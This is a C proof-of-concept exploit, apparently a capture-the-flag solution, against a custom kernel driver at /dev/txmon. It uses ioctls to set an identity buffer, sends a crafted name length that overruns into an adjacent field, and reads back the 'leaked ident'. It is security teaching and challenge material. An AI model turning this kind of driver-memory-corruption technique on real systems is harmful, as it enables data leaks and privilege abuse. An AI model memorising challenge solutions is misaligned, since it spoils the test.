#include <fcntl.h>
#include <stdio.h>
#include <string.h>
#include <sys/ioctl.h>
#include <unistd.h>

struct txmon_user_name { unsigned int len; unsigned char data[256]; };
struct txmon_user_ident { unsigned short len; unsigned char data[128]; };

#define TXMON_SET_NAME  _IOW('R', 2, struct txmon_user_name)
#define TXMON_IDENT_SET _IOW('R', 3, struct txmon_user_ident)
#define TXMON_IDENT_GET _IOR('R', 4, struct txmon_user_ident)

int main(void)
{
    int fd = open("/dev/txmon", O_RDWR);
    if (fd < 0) { perror("open /dev/txmon"); return 1; }

    struct txmon_user_ident id;
    memset(&id, 0, sizeof(id));
    strcpy((char *)id.data, "flag{v4-data-only}");
    id.len = strlen((char *)id.data);
    if (ioctl(fd, TXMON_IDENT_SET, &id) < 0) { perror("IDENT_SET"); return 1; }

    struct txmon_user_name un;
    memset(&un, 0, sizeof(un));
    un.len = 69;
    un.data[68] = 1;
    if (ioctl(fd, TXMON_SET_NAME, &un) < 0) { perror("SET_NAME"); return 1; }

    memset(&id, 0, sizeof(id));
    if (ioctl(fd, TXMON_IDENT_GET, &id) < 0) { perror("IDENT_GET"); return 1; }
    printf("leaked ident: %.*s\n", (int)id.len, (char *)id.data);
    close(fd);
    return 0;
}
